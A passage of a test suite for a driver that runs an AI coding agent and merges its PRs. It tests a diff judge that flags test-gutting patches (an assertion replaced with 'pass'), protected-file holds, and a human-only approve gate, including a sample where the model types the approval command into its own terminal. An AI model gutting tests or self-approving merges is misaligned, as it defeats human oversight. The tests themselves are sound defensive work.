    w.required = '[{"bucket":"pass"}]'
    for (let i = 0; i < 50; i++) await w.clock.advance(TICK)
    expect(w.merged).toEqual([])
    expect(w.runs.some(r => r.startsWith('gh run cancel'))).toBe(false)
    for (let i = 0; i < 16; i++) await w.clock.advance(TICK)
    expect(w.runs.filter(r => r.startsWith('gh run cancel 9 '))).toHaveLength(1)
    w.runList = '[{"databaseId":9,"status":"completed","workflowName":"Windows"}]'
    await w.clock.advance(TICK)
    expect(mergedAt(w)).toEqual([TIP1])
  })

  test('no checks reported right after the PR opens waits for the grace, then counts as no CI', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.checks = ''
    await planned($, w)
    await meet($, w)
    expect(w.merged).toHaveLength(0)
    for (let i = 0; i < 4; i++) await w.clock.advance(TICK)
    expect(w.merged).toHaveLength(1)
  })

  test('a merge whose reply was lost (a 502 after GitHub merged it) counts as merged (P3)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.mergeFails = true
    await planned($, w)
    await meet($, w)
    expect((await cmd($, 'status')).text).toContain('1 merged, 0 held')
    expect(w.adds).toHaveLength(2)
  })

  test('a PR closed under the run is opened again once, then held', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.checks = '[{"bucket":"pending"}]'
    await planned($, w)
    await meet($, w)
    w.prState = 'CLOSED'
    w.checks = '[{"bucket":"pass"}]'
    await w.clock.advance(TICK)
    expect(w.runs.some(r => r.startsWith('gh pr reopen 7 --repo o/r'))).toBe(true)
    expect(w.merged).toHaveLength(1)
  })

  test('the check runs in a fresh checkout of the head fetched from origin before landing; a fix goal lands it', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.freshExit = 1
    await planned($, w)
    await meet($, w)
    expect(w.runs).toContain(`git -C /repo fetch -q origin ${BR1}`)
    expect(w.runs).toContain(`git -C /repo worktree add --detach /repo/worktrees/auto-verify origin/${BR1}`)
    expect(w.merged).toHaveLength(0)
    expect(w.files.get(GOALS) ?? '').toContain(`fresh checkout of origin/${BR1}`)
    w.freshExit = 0
    await w.clock.advance(TICK)
    await meet($, w)
    await w.clock.advance(TICK)
    expect(w.merged).toHaveLength(1)
  })
})

describe('the diff judge (1.12.0)', () => {
  const PATCH = 'diff --git a/tests/test_a.py b/tests/test_a.py\n--- a/tests/test_a.py\n+++ b/tests/test_a.py\n@@ -1,3 +1,2 @@\n def test_a():\n-    assert f(2) == 4\n+    pass\n'
  const gate = (w: W, verdict: string) => {
    w.mergeBase = 'abc1234'
    w.nameStatus = 'M\ttests/test_a.py\nM\tsrc/a.py\n'
    w.patch = PATCH
    w.verdicts.push('{"clauses": [{"clause": "the goal", "evidence": "tests pass", "met": true}], "met": true, "reason": "tests pass"}', verdict)
  }
  const activity = (w: W) => w.files.get(LOG) ?? ''

  test('diff judge: a circumventing diff is held for a person with the PR left open and labelled, after the check re-ran on the base tests', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    await planned($, w)
    gate(w, '{"verdict": "circumvents", "reason": "tests/test_a.py replaces its assertion with pass"}')
    const stop = await $.classic.Stop(STOP)
    expect(stop).toBeDefined()
    await w.clock.advance(1_200)
    expect(w.runs).toContain('git -C /repo/worktrees/auto-verify checkout abc1234 -- tests/test_a.py')
    expect(w.merged).toHaveLength(0)
    expect(w.runs.some(r => r.startsWith('gh pr edit 7') && r.includes('--add-label auto-claude:needs-human'))).toBe(true)
    expect(w.runs.some(r => r.startsWith('gh pr comment 7') && r.includes('Held for a person'))).toBe(true)
    expect(w.runs.some(r => r.startsWith('gh pr close'))).toBe(false)
    expect(w.notifies.some(n => n.includes('held') && n.includes('diff judge: circumvents'))).toBe(true)
    expect(activity(w)).toContain('"event":"diff-judge"')
    expect(activity(w)).toContain('"action":"hold"')
  })

  test('diff judge: ok lets it land; unsure on a diff that only adds code goes on with a note', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    await planned($, w)
    gate(w, '{"verdict": "ok", "reason": "implements f"}')
    await meet($, w)
    expect(w.merged).toHaveLength(1)
    expect(activity(w)).toContain('"verdict":"ok"')
  })

  test('diff judge: unsure holds a diff that touched existing tests; a judge that fails to answer counts as unsure', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    await planned($, w)
    gate(w, 'not json at all')
    await $.classic.Stop(STOP)
    await w.clock.advance(1_200)
    expect(w.merged).toHaveLength(0)
    expect(activity(w)).toContain('"verdict":"unsure"')
    expect(activity(w)).toContain("did not parse")
  })

  test('diff judge: with no merge base the gate is skipped and logged, and the milestone lands', async ($, on) => {
    const w = world(on)
    w.github = true
    await planned($, w)
    await meet($, w)
    expect(w.merged).toHaveLength(1)
    expect(activity(w)).toContain('"verdict":"skipped"')
  })

  test('diff judge: the ask gives the judge 4000 tokens and an unanswered call is asked once more (1.73.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    await planned($, w)
    gate(w, '{"verdict": "ok", "reason": "implements f"}')
    w.emptyReply = 1
    await meet($, w)
    expect(w.merged).toHaveLength(1)
    expect(w.completes.filter(n => n === 4000)).toHaveLength(2)
    expect(activity(w)).toContain('"verdict":"ok"')
  })

  // Three PRs were held in five days for a judge that said nothing (an API error, two empty replies).
  test('diff judge: a judge that says nothing holds nothing: it is asked again 15 min later, and the PR lands on its answer', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    await planned($, w)
    gate(w, '{"verdict": "ok", "reason": "implements f"}')
    w.emptyReply = 2
    await $.classic.Stop(STOP)
    await w.clock.advance(1_200)
    expect(w.merged).toHaveLength(0)
    expect(activity(w)).toContain('"action":"later"')
    // Between the asks nothing is judged or checked again.
    const checks = w.runs.filter(r => r.includes('auto-verify')).length
    for (let i = 0; i < 28; i++) await w.clock.advance(TICK)
    expect(w.completes.filter(n => n === 4000)).toHaveLength(2)
    expect(w.runs.filter(r => r.includes('auto-verify')).length).toBe(checks)
    for (let i = 0; i < 4; i++) await w.clock.advance(TICK)
    expect(w.merged).toHaveLength(1)
    expect(w.notifies.some(n => n.includes('held:'))).toBe(false)
  })

  test('diff judge: one that stays silent for 4 h still holds the PR for a person', { timeoutMs: 300_000, options: { ciPollSec: 120 } }, async ($, on) => {
    const w = world(on)
    w.github = true
    await planned($, w)
    gate(w, '{"verdict": "ok", "reason": "implements f"}')
    w.emptyReply = 1000
    await $.classic.Stop(STOP)
    for (let i = 0; i < 52; i++) await w.clock.advance(5 * MIN)
    expect(w.merged).toHaveLength(0)
    expect(w.notifies.some(n => n.includes('held:') && n.includes('did not answer'))).toBe(true)
  })
})

describe('protected paths (1.15.0)', () => {
  const touch = (w: W, files: string[]) => {
    w.nameStatus = files.map(f => `M\t${f}`).join('\n')
  }

  test('protected: a PR touching a built-in protected path is labelled and left for a person, then goes on as merged once they land it', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    await planned($, w)
    touch(w, ['.github/workflows/ci.yml', 'src/a.py'])
    await meet($, w)
    expect(w.merged).toHaveLength(0)
    expect(w.runs.some(r => r.startsWith('gh pr edit 7') && r.includes('auto-claude:needs-human'))).toBe(true)
    expect(w.runs.some(r => r.startsWith('gh pr comment 7') && r.includes('.github/workflows/ci.yml') && !r.includes('src/a.py'))).toBe(true)
    expect(w.notifies.some(n => n.includes('changes protected files') && n.includes('waits for a person'))).toBe(true)
    expect(w.files.get(LOG)).toContain('"event":"awaiting-human"')
    // Still open: polled, never merged by the driver, and the run does not finish.
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(w.merged).toHaveLength(0)
    expect((await cmd($, 'status')).text).toContain('auto-claude on')
    // The status line asks for the person, in red, ahead of the run's counts
    // (with the session at work on the next milestone, not idle).
    await turnStart($)
    await w.clock.advance(TICK)
    expect(w.files.get(PIECE)).toMatch(/^!auto·needs you: approve #7 \d+m·R1·M/)
    // A person merges it.
    w.prState = 'MERGED'
    await w.clock.advance(TICK)
    expect(w.notifies.some(n => n.includes('was landed by a person'))).toBe(true)
    expect(w.notifies.some(n => n.includes('merged PR #7'))).toBe(true)
    expect(w.merged).toHaveLength(0)
  })

  test('protected: the globs come from .claude/protected.json on the remote default branch, never the milestone branch', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.protectedJson = '{"paths": ["harness/hooks/{guards,tamper}.ts", "fixtures/**"], "reason": "detectors"}'
    await planned($, w)
    touch(w, ['fixtures/tamper-v1/cases.json'])
    await meet($, w)
    expect(w.runs).toContain('git -C /repo show origin/main:.claude/protected.json')
    expect(w.runs.some(r => r.includes(' show ') && r.includes('goal/01'))).toBe(false)
    expect(w.merged).toHaveLength(0)
    expect(w.files.get(LOG)).toContain('fixtures/tamper-v1/cases.json')
  })

  test('protected: a PR a person closes holds its milestone; one touching nothing protected merges as before', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    await planned($, w)
    touch(w, ['.claude/auto-deploy.json'])
    await meet($, w)
    expect(w.merged).toHaveLength(0)
    w.prState = 'CLOSED'
    await w.clock.advance(TICK)
    expect(w.notifies.some(n => n.includes('held') && n.includes('a person closed PR #7'))).toBe(true)
    w.prState = 'OPEN'
    touch(w, ['src/b.py'])
    await w.clock.advance(TICK)
    await meet($, w)
    await w.clock.advance(TICK)
    expect(w.merged.length).toBeGreaterThan(0)
  })
})

describe('a person in the loop (1.18.0)', () => {
  const touch = (w: W, files: string[]) => {
    w.nameStatus = files.map(f => `M\t${f}`).join('\n')
  }
  const awaiting = async ($: Engine, w: W) => {
    w.github = true
    await planned($, w)
    touch(w, ['.github/workflows/ci.yml'])
    await meet($, w)
    expect(w.merged).toHaveLength(0)
  }
  const HEAD = 'tip-of-origin/goal/01-add-returns-a-b'

  test('start while a run is on replaces it with the new aim, says what was dropped, and logs the old run\'s end', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    const text = (await cmd($, 'start --once sub too')).text ?? ''
    expect(text).toContain('Replaced the run that was on (phase run')
    expect(text).toContain('auto-claude on in /repo')
    expect(text).not.toContain('already on')
    expect(w.files.get(LOG)).toContain('replaced by a new /auto-claude start')
    await w.clock.advance(200)
    expect(w.prompts.at(-1)).toContain('Their aim: sub too')
    const status = (await cmd($, 'status')).text ?? ''
    expect(status).toContain('auto-claude on · phase plan')
    // The old run's milestone is not judged under the new plan.
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    expect(w.evaluations).toBe(0)
  })

  test('start that cannot start leaves the run that is on as it was', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    w.files.set('/repo/.claude/auto-deploy.json', '{"codeql": "python"}')
    expect((await cmd($, 'start other aim')).text).toContain('Not started: .claude/auto-deploy.json needs a "command" string')
    expect((await cmd($, 'status')).text).toContain('auto-claude on · phase run')
    expect(w.files.get(LOG) ?? '').not.toContain('run-stopped')
  })

  test('start while an awaiting PR is open names it as no longer followed', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await awaiting($, w)
    expect((await cmd($, 'start --once next')).text).toContain('Its open PRs are no longer followed: #7 (awaiting-human)')
  })

  test('off stops the run like stop', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    expect((await cmd($, 'off')).text).toContain('Stopped.')
    expect((await cmd($, 'status')).text).toContain('phase stopped')
  })

  test('approve: the person approves a PR awaiting them, and the driver merges that head and goes on as after a merge', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await awaiting($, w)
    expect((await cmd($, 'status')).text).toContain('/auto-claude approve 7 merges it')
    expect(w.notifies.some(n => n.includes('/auto-claude approve 7'))).toBe(true)
    expect(w.runs.some(r => r.startsWith('gh pr comment 7') && r.includes('/auto-claude approve 7'))).toBe(true)
    const text = (await cmd($, 'approve')).text ?? ''
    expect(text).toContain(`Approved PR #7 at ${HEAD.slice(0, 8)}`)
    await w.clock.advance(TICK)
    expect(w.merged).toHaveLength(1)
    expect(w.merged[0]).toContain(`--match-head-commit ${HEAD}`)
    expect(w.notifies.some(n => n.includes('merged as the person approved'))).toBe(true)
    expect(w.notifies.some(n => n.includes('merged PR #7'))).toBe(true)
    expect(w.files.get(LOG)).toContain('"event":"approved-merge"')
    // Used once: nothing more is merged on later ticks.
    await w.clock.advance(TICK)
    expect(w.merged).toHaveLength(1)
  })

  const personTurn = ($: Engine, text: string) => $.prompt.submit({ text, origin: { kind: 'composer' } } as never)
  const mergeTool = ($: Engine, pr: number) => $.tool.call({ tool: 'mcp__auto-claude__merge_pr', pr } as never) as Promise<{ result?: string }>

  test('merge_pr: refused in a turn the driver opened, queued in one the person opened, then merged at the checked head with its branch kept (1.25.0)', async ($, on) => {
    const w = world(on)
    w.github = true
    await planned($, w)
    await $.prompt.submit({ text: 'kickoff', origin: { kind: 'plugin' } } as never)
    expect((await mergeTool($, 12)).result).toContain('Refused: merge_pr counts only in a turn the person opened')
    await personTurn($, 'PR #12 머지해줘')
    const queued = (await mergeTool($, 12)).result ?? ''
    expect(queued).toContain('PR #12 (feat/x at tip-of-')
    await w.clock.advance(TICK)
    const merge = w.merged.find(m => m.startsWith('gh pr merge 12'))
    expect(merge).toBeDefined()
    expect(merge).toContain('--match-head-commit tip-of-origin/feat/x')
    expect(merge).not.toContain('--delete-branch')
    expect(w.files.get('/repo/.claude/auto-activity.log')).toContain('"event":"adopted"')
  })

  test('merge_pr: a PR changing protected files is refused with the approve line; the typed approve merges it (1.25.0)', async ($, on) => {
    const w = world(on)
    w.github = true
    await planned($, w)
    touch(w, ['.github/workflows/ci.yml'])
    await personTurn($, 'merge #12')
    expect((await mergeTool($, 12)).result).toContain('Tell the person to type exactly: /auto-claude approve 12')
    expect((await cmd($, 'approve 12')).text).toContain('PR #12 (feat/x')
    for (let i = 0; i < 3 && !w.merged.some(m => m.startsWith('gh pr merge 12')); i++) await w.clock.advance(TICK)
    expect(w.merged.find(m => m.startsWith('gh pr merge 12'))).toContain('--match-head-commit')
  })

  test('merge_pr: a closed PR is not queued (1.25.0)', async ($, on) => {
    const w = world(on)
    w.github = true
    w.extState = 'CLOSED'
    await planned($, w)
    await personTurn($, 'merge #12')
    expect((await mergeTool($, 12)).result).toContain('Not merged: PR #12 is closed, not open')
  })

  test('approve: the status line stops asking for the person as soon as they approve, before the merge', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await awaiting($, w)
    await turnStart($)
    await w.clock.advance(TICK)
    expect(w.files.get(PIECE)).toMatch(/^!auto·needs you: approve #7 /)
    await cmd($, 'approve')
    // Written by the command itself: no tick has run yet.
    expect(w.merged).toHaveLength(0)
    expect(w.files.get(PIECE)).toMatch(/^auto·merging approved #7·/)
    expect(w.files.get(PIECE)).not.toContain('needs you')
  })

  test('approve: a head pushed after the approval puts the status line back to asking for the person', async ($, on) => {
    const w = world(on)
    await awaiting($, w)
    await turnStart($)
    await cmd($, 'approve 7')
    w.prHead = 'moved123456'
    await w.clock.advance(TICK)
    expect(w.merged).toHaveLength(0)
    expect(w.files.get(PIECE)).toMatch(/^!auto·needs you: approve #7 /)
  })

  test('approve: a command the person did not type is refused, and nothing merges', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await awaiting($, w)
    const res = await $.command.run({ command: 'auto-claude', args: 'approve 7', origin: { kind: 'plugin', name: 'x' }, presentation: { isFullscreen: false, columns: 80 } } as never)
    expect(res.text).toContain('Refused')
    // Nor can the model type it into its own terminal, where it would read as the person's.
    expect((await $.tool.call({ tool: 'Bash', command: "tmux send-keys -t de '/auto-claude approve 7' Enter" } as never)).deny).toContain("the person's word alone")
    await w.clock.advance(TICK)
    expect(w.merged).toHaveLength(0)
  })

  test('approve: a head pushed after the approval voids it; a PR number that does not wait is named', async ($, on) => {
    const w = world(on)
    await awaiting($, w)
    // 1.25.0: a PR the run did not build is the person's to merge; a closed one is named as such.
    w.extState = 'CLOSED'
    expect((await cmd($, 'approve 9')).text).toContain('Not merged: PR #9 is closed, not open')
    expect((await cmd($, 'approve 7')).text).toContain('Approved PR #7')
    w.prHead = 'moved123456'
    await w.clock.advance(TICK)
    expect(w.merged).toHaveLength(0)
    expect(w.notifies.some(n => n.includes('its head moved since it was approved'))).toBe(true)
    await w.clock.advance(TICK)
    expect(w.merged).toHaveLength(0)
  })

  test('approve: a merge GitHub refuses is told once and the approval is spent, not retried every tick', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await awaiting($, w)
    w.mergeRefused = true
    await cmd($, 'approve 7')
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(w.notifies.filter(n => n.includes('the approved merge failed'))).toHaveLength(1)
    expect(w.runs.filter(r => r.startsWith('gh pr merge 7')).length).toBe(1)
    expect((await cmd($, 'status')).text).toContain('PR #7 waits for the person')
  })

  test('approve: a merge GitHub refuses while checks run keeps the approval, is told once, and lands once they finish (1.61.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await awaiting($, w)
    w.mergeRefused = true
    w.refusal = 'GraphQL: Pull request is not mergeable: the base branch policy prohibits the merge. (mergePullRequest)'
    w.rollup = [{ __typename: 'CheckRun', name: 'test (windows)', status: 'IN_PROGRESS', conclusion: '' }]
    await cmd($, 'approve 7')
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(w.notifies.some(n => n.includes('the approved merge failed'))).toBe(false)
    expect(w.notifies.filter(n => n.includes('GitHub refused the approved merge until they finish, and the approval stands'))).toHaveLength(1)
    // Tried once, then only looked at while the check runs.
    expect(w.runs.filter(a => a.startsWith('gh pr merge 7')).length).toBe(1)
    w.rollup = [{ __typename: 'CheckRun', name: 'test (windows)', status: 'COMPLETED', conclusion: 'SUCCESS' }]
    w.mergeRefused = false
    await w.clock.advance(TICK)
    expect(w.merged).toHaveLength(1)
  })

  test('a tick already past its reads when the run is stopped under it neither merges nor writes the run back on', async ($, on) => {
    const w = world(on)
    w.github = true
    await planned($, w)
    // The stop lands while this tick is between its reads and its merge.
    w.midRun = { match: 'gh pr view', go: () => void cmd($, 'stop') }
    await meet($, w)
    await w.clock.advance(TICK)
    expect(w.midRun.fired).toBe(true)
    expect(w.merged).toHaveLength(0)
    expect((await cmd($, 'status')).text).toContain('phase stopped')
  })

  test('the owning session is told what waits on the person and how they let it land', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await awaiting($, w)
    const sections = ((await compose($)) as unknown as { sections: Array<{ id: string; text: string }> }).sections
    const note = sections.find(s => s.id === 'auto-claude:awaiting')
    expect(note?.text).toContain('PR #7 waits for the person')
    expect(note?.text).toContain('/auto-claude approve <pr>')
    expect(note?.text).toContain('Never say auto-claude will merge it on its own')
  })

  test('a Stop while a background git commit runs is not judged; one without it is', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    w.dirty = 'M  calc.py\n'
    const commit = { ...STOP, background_tasks: [{ id: 'b1', type: 'shell', status: 'running', description: 'commit', command: "git add calc.py && git commit -q -F - <<'EOF'" }] }
    for (let i = 0; i < 4; i++) expect((await $.classic.Stop(commit as never)).block).toBeUndefined()
    expect(w.files.get(LOG)).toContain('"event":"commit-in-flight"')
    expect(w.files.get(LOG) ?? '').not.toContain('"event":"unmet"')
    expect(w.files.get(GOALS)).not.toMatch(/- \[!\]/)
    expect((await $.classic.Stop(STOP)).block).toContain('uncommitted changes')
  })

  test('a commit wait: the check does not run under it, the watchdog does not wake the session, and a clean Stop resets its clock', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    const commit = { ...STOP, background_tasks: [{ id: 'b1', type: 'shell', status: 'running', description: 'commit', command: 'git commit -q -m x' }] }
    w.dirty = 'M  calc.py\n'
    // The final check is a job now (1.72.0): its start is what shows it ran.
    const checks = () => w.runs.filter(r => r.startsWith('bash -lc ') && !r.includes('auto-verify')).length + w.finalJobStarts
    const before = checks()
    await turnStart($)
    expect((await $.classic.Stop(commit as never)).block).toBeUndefined()
    await turnEnd($)
    expect(checks()).toBe(before)
    // Ten quiet minutes: no wake while the commit runs.
    for (let i = 0; i < 20; i++) await w.clock.advance(TICK)
    expect(w.prompts.filter(p => p.includes('the session sat idle'))).toHaveLength(0)
    // The commit lands; a clean Stop clears the wait, and a later slow commit 31 min on is waited on again.
    w.dirty = ''
    w.verdicts.push('{"clauses": [{"clause": "the goal", "evidence": "more to do", "met": false}], "met": false, "reason": "more to do"}')
    await $.classic.Stop(STOP)
    // A turn runs meanwhile (the watchdog stays out of it).
    await turnStart($)
    await w.clock.advance(31 * 60_000)
    w.dirty = 'M  calc.py\n'
    expect((await $.classic.Stop(commit as never)).block).toBeUndefined()
    expect((w.files.get(LOG) ?? '').match(/"event":"commit-in-flight"/g)?.length).toBe(2)
  })
})

const REFUSED = 'API Error: 402 OpenGateway: Your account has no available balance. The API key is suspended for billing'
const refuse = async ($: Engine, error = 'unknown', text = REFUSED) => {
  await turnStart($)
  await $.classic.StopFailure({ error, last_assistant_message: text } as never)
  await $.turn.complete({ answer: '', reason: 'error', turnId: 't', durationMs: 1, isAborted: false } as never)
}
// `ticks` ticks in which every prompt opens a turn the API refuses.
async function refusing($: Engine, w: W, ticks: number, error?: string, text?: string) {
  let seen = w.prompts.length
  for (let i = 0; i < ticks; i++) {
    await w.clock.advance(TICK)
    if (w.prompts.length > seen) {
      await $.turn.start({ text: w.prompts.at(-1)!, turnId: 't' } as never)
      await $.classic.StopFailure({ error: error ?? 'unknown', last_assistant_message: text ?? REFUSED } as never)
      await $.turn.complete({ answer: '', reason: 'error', turnId: 't', durationMs: 1, isAborted: false } as never)
    }
    seen = w.prompts.length
  }
}

describe('an outage from every side (1.79.0)', () => {
  const DONE = 'test -f /data/done'
  const JOB = 'tmux has-session -t j'
  const status = async ($: Engine) => String((await cmd($, 'status')).text)
  // One milestone, then lines that wait.
  async function waits($: Engine, w: W, lines: string) {
    w.cmdExit.set(DONE, 1)
    w.cmdExit.set(JOB, 0)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, `- [ ] add() returns a+b :: check: true\n${lines}`)
    await ready($)
    await w.clock.advance(1_200)
  }

  test('one refused turn, then a session that opens none: the prompts are counted as untaken, the person hears, and they go hourly', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await refuse($, 'overloaded', 'API Error: 529 Overloaded')
    const before = w.prompts.length
    for (let i = 0; i < 360; i++) await w.clock.advance(TICK)
    expect(w.prompts.length - before).toBeLessThan(9)
    expect(w.notifies.filter(n => n.includes("opens no turn for the run's prompts"))).toHaveLength(1)
    expect(w.files.get(GOALS)).toBe(QUEUE)
    expect(await status($)).not.toContain('the API refuses')
  })

  test('a planning turn that hangs open after a refused one is taken for hung as any other', { timeoutMs: 180_000, options: { ciPollSec: 120 } }, async ($, on) => {
    const w = world(on)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    await w.clock.advance(200)
    await refuse($, 'overloaded', 'API Error: 529 Overloaded')
    await turnStart($)
    for (let i = 0; i < 42; i++) await w.clock.advance(10 * MIN)
    expect(w.notifies.some(n => n.includes('the planning turn has been open 5 h'))).toBe(true)
    expect(await status($)).toContain('phase stopped')
  })

  const tool = ($: Engine, agentId?: string) => $.tool.call({ tool: 'Bash', command: 'git status', ...(agentId === undefined ? {} : { agentId }) } as never)

  test('a turn that ends well, or works on for 10 min, ends it; a run that needs no turn is not called down', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    const answers = () => w.notifies.filter(n => n.includes('the API answers again')).length
    await waits($, w, `- [ ] train :: check: true :: after: ${DONE} :: alive: ${JOB} :: within: 90h\n`)
    await refuse($)
    expect(await status($)).toContain('the API refuses every turn')
    await turnStart($)
    expect(await status($)).not.toContain('the API refuses')
    await tool($)
    expect(answers()).toBe(0)
    await w.clock.advance(11 * MIN)
    await tool($)
    expect(answers()).toBe(1)
    await turnEnd($)
    await meet($, w)
    await w.clock.advance(TICK)
    // Only the wait is left: a last turn that failed keeps nothing from going on.
    await refuse($)
    for (let i = 0; i < 20; i++) await w.clock.advance(TICK)
    expect(await status($)).not.toContain('the API refuses')
  })

  test('turns that each call a tool and are then refused back off, and the person hears once', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await refuse($, 'invalid_request', 'prompt is too long')
    let seen = w.prompts.length
    let turns = 0
    for (let i = 0; i < 240; i++) {
      await w.clock.advance(TICK)
      if (w.prompts.length > seen) {
        turns++
        await turnStart($)
        await tool($)
        await $.classic.StopFailure({ error: 'invalid_request', last_assistant_message: 'prompt is too long' } as never)
        await $.turn.complete({ answer: '', reason: 'error', turnId: 't', durationMs: 1, isAborted: false } as never)
      }
      seen = w.prompts.length
    }
    expect(turns).toBeLessThan(12)
    expect(w.notifies.filter(n => n.includes('the API refuses every turn'))).toHaveLength(1)
    expect(w.notifies.some(n => n.includes('the API answers again'))).toBe(false)
  })

  test('a last turn that failed neither freezes a wait nor hides it: with nothing being built the late line is asked about', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await waits($, w, `- [ ] train :: check: true :: after: ${DONE} :: within: 60m\n`)
    await meet($, w)
    await turnEnd($)
    await w.clock.advance(TICK)
    await refuse($)
    for (let i = 0; i < 140; i++) await w.clock.advance(TICK)
    expect(w.prompts.filter(p => p.includes('A wait looks late'))).toHaveLength(1)
  })

  test('a job found alive again leaves nothing unread: status is clear, and its later death is told', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await waits($, w, `- [ ] train :: check: true :: after: ${DONE} :: alive: ${JOB} :: within: 90h\n`)
    await meet($, w)
    await turnEnd($)
    await w.clock.advance(TICK)
    w.cmdExit.set(JOB, 1)
    await refusing($, w, 20)
    w.cmdExit.set(JOB, 0)
    for (let i = 0; i < 10; i++) await w.clock.advance(TICK)
    expect(await status($)).not.toContain('the API refuses')
    const told = w.notifies.filter(n => n.includes('looks dead')).length
    w.cmdExit.set(JOB, 1)
    await refusing($, w, 60)
    expect(w.notifies.filter(n => n.includes('looks dead'))).toHaveLength(told + 1)
  })

  test('a subagent at work does not make a prompt taken: a session that opens no turn blocks nothing', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await turnStart($)
    await turnEnd($)
    let seen = w.prompts.length
    for (let i = 0; i < 480; i++) {
      await w.clock.advance(TICK)
      if (w.prompts.length > seen) await tool($, 'sub')
      seen = w.prompts.length
    }
    expect(w.files.get(GOALS)).toBe(QUEUE)
    expect(w.notifies.some(n => n.includes("opens no turn for the run's prompts"))).toBe(true)
  })

  test('a turn refused while a Stop had left a subagent running is tried again within minutes', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await turnStart($)
    await $.classic.Stop({ ...STOP, background_tasks: [{ id: 'a1', type: 'subagent', status: 'running', description: 'x' }] } as never)
    await turnEnd($)
    await refuse($)
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    expect(w.prompts.some(p => p.includes('the API refused the last turn'))).toBe(true)
  })

  test('a stop ends the wait for a silent evaluator: nothing is prompted or guarded after it', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    w.verdicts.push('throw')
    await turnStart($)
    await $.classic.Stop(STOP)
    await turnEnd($)
    await cmd($, 'stop')
    const before = w.prompts.length
    for (let i = 0; i < 40; i++) await w.clock.advance(TICK)
    expect(w.prompts).toHaveLength(before)
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
  })

  test('a resume starts the run\'s clocks anew: an outage before it buys no time', { timeoutMs: 120_000, options: { ciPollSec: 120, maxHours: 2 } }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await refuse($)
    await refusing($, w, 3 * 120)
    await cmd($, 'stop')
    await w.clock.advance(600 * MIN)
    await cmd($, 'resume')
    await turnStart($)
    for (let i = 0; i < 13; i++) await w.clock.advance(10 * MIN)
    expect(w.notifies.some(n => n.includes('time cap (2 h) was reached'))).toBe(true)
  })

  test('its hours are not the run\'s: the time cap leaves them out', { timeoutMs: 120_000, options: { ciPollSec: 120, maxHours: 2 } }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await refuse($)
    await refusing($, w, 3 * 120)
    expect(w.notifies.some(n => n.includes('time cap'))).toBe(false)
    await turnStart($)
    await tool($)
    for (let i = 0; i < 14; i++) await w.clock.advance(10 * MIN)
    expect(w.notifies.some(n => n.includes('the time cap (2 h, not counting 3 h of waiting)'))).toBe(true)
  })

  test('a diff judge that is silent with the session is not held against the PR, and what was proved is not proved again', { timeoutMs: 300_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    await planned($, w)
    w.mergeBase = 'abc1234'
    w.nameStatus = 'M\ttests/test_a.py\nM\tsrc/a.py\n'
    w.patch = 'diff --git a/tests/test_a.py b/tests/test_a.py\n--- a/tests/test_a.py\n+++ b/tests/test_a.py\n@@ -1,3 +1,2 @@\n def test_a():\n-    assert f(2) == 4\n+    pass\n'
    w.verdicts.push('{"clauses": [{"clause": "the goal", "evidence": "tests pass", "met": true}], "met": true, "reason": "tests pass"}')
    w.emptyReply = 100_000
    await $.classic.Stop(STOP)
    await w.clock.advance(1_200)
    await refuse($)
    await refusing($, w, 5 * 120)
    expect(w.notifies.some(n => n.includes('held:'))).toBe(false)
    const checkouts = w.runs.filter(r => r.includes('worktree add --detach /repo/worktrees/auto-verify')).length
    expect(checkouts).toBeLessThan(4)
    w.emptyReply = 0
